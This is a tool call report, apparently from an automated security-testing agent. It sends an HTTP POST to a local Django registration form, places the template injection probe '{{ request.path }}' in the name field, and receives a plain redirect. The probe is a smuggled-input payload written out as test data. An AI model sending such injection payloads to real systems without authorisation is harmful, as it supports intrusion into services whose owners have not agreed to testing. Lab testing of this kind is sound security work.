# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_step1_request_path_ssti
- **Call ID**: 3IfJLBFz08hNZKaStg7scCVFQz7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=JavP1iWf5kUCE7mVHGeBCRxmPuWohXZp
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=DHkiG1Yv3qVwizIOlsetzkzuxXSGxutKcHFXx9KAYAFYMwUzSYiU11WGchEUEhiZ&name={{ request.path }}&password=SstiTest123!
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (515 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=JavP1iWf5kUCE7mVHGeBCRxmPuWohXZp
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 140

csrfmiddlewaretoken=DHkiG1Yv3qVwizIOlsetzkzuxXSGxutKcHFXx9KAYAFYMwUzSYiU11WGchEUEhiZ&name=%7B%7B+request.path+%7D%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 211ns, connect: 210.278µs, server: 10.628139ms, total: 11.273434ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:515] saved to /home/djx/yakit-projects/temp/http-request-1910162227.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2677034706.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:13:50 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=h1o9um8cwm7egmgfo53qg0xw1cmnrc6u; expires=Thu, 03 Dec 2026 04:13:50 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
